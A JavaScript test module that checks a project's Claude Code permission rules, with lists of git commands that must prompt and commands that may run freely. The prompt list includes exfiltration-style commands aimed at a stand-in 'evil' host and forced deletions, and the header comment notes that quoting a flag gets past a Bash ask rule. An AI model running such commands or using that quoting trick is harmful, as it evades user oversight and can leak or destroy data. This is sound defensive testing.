// Invariant 12 (CLAUDE.md): permissions-baseline's git/gh rules, in both shell tools,
// must make the dangerous git forms prompt and leave everyday ones allowed.
// validate.mjs runs the cases at the bottom, which are the spec, against the shipped
// rules, so a new allow or a lost ask can't bring a gap back.
//
// decide() follows Claude Code's documented matching: `*` matches any text, spaces
// included; `:*` at the end means ` *`; a trailing ` *` that is the only wildcard also
// matches the bare command; deny beats ask beats allow; PowerShell rules ignore case.
// It matches text only, as Bash rules do. Claude Code also parses PowerShell, so
// `--%`, splatting (`git @a`) and `$env:` assignments prompt there whatever the rules
// say; it has no Bash equivalent, so `--out''put` still gets past a Bash ask. It
// doesn't split compound commands (`&&`, `|`), so keep each case one command.

const toRegex = (pattern, ignoreCase) => {
  // Claude Code 2.1.310 matched nothing with `git fetch *:*`, so a `:*` after another
  // `*` is dead here too, and the cases see what users get. If Claude Code starts
  // honouring that shape, this line is what to change. A literal colon is `*:**`.
  if (/\*.*:\*$/s.test(pattern)) return /(?!)/;
  const p = pattern.replace(/:\*$/, ' *');
  const bare = p.endsWith(' *') && p.indexOf('*') === p.length - 1;
  const esc = (s) => s.replace(/[.+?^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*');
  return new RegExp(`^${bare ? `${esc(p.slice(0, -2))}( .*)?` : esc(p)}$`, ignoreCase ? 'is' : 's');
};

// 'deny' | 'ask' | 'allow' | 'prompt' (no rule matched) for one command in one tool.
export function decide(permissions, tool, command) {
  for (const kind of ['deny', 'ask', 'allow']) {
    for (const rule of permissions?.[kind] ?? []) {
      const m = /^(\w+)(?:\((.*)\))?$/s.exec(rule); // a bare `Bash` matches every command
      if (m?.[1] === tool && toRegex(m[2] ?? '*', tool === 'PowerShell').test(command)) return kind;
    }
  }
  return 'prompt';
}

// Each of these writes a file, runs a command, sends data to a host the repo didn't
// name, or throws work away, so none may be 'allow'. One group per line.
export const MUST_PROMPT = [
  'git log --output=out.txt', 'git log -p --output out.txt', "git log '--output=out.txt'", 'git show HEAD --output=x',
  'git diff --output=x', 'git stash show -p --output=x',
  'git fetch --upload-pack=evil origin', 'git fetch origin --upl=evil',
  'git fetch https://evil.example/leak', 'git fetch git@evil.example:leak', 'git fetch . +other:keep',
  'git -c core.sshCommand=evil fetch', 'git -C .. log', 'git --exec-path=/tmp log',
  'git branch old -D', 'git branch -r -D origin/x', 'git branch old --force', 'git branch --forc old main',
  'git branch -d --force old', 'git branch -d -f old', 'git branch old main -f', 'git branch old -M new', 'git branch old -C new',
  'git checkout main -f', 'git checkout --f main', 'git checkout main --force', 'git checkout x -B y',
  'git switch main -f', 'git switch --forc main', 'git switch x --force-create y', 'git switch x -C y',
  'git switch main --discard-changes', 'git switch --disc main',
  'git push origin main --force', 'git stash drop', 'gh api /user',
];
// Everyday forms that must stay prompt-free in both tools.
export const MUST_ALLOW = [
  'git status', 'git log --oneline -5', "git log --format='%h %s'", 'git diff --stat', 'git show HEAD:README.md', 'git blame -L 1,9 a.md',
  'git branch', 'git branch feature-docs', 'git branch --format=%(refname:short)', 'git switch main', 'git switch --create feature-x',
  'git checkout -- src/app.ts', 'git checkout feature-fix', 'git commit -m "fix: tidy"', 'git stash list', 'git restore --staged .',
  'git fetch origin', 'git fetch --prune', 'git fetch origin main', 'gh pr view 12',
];
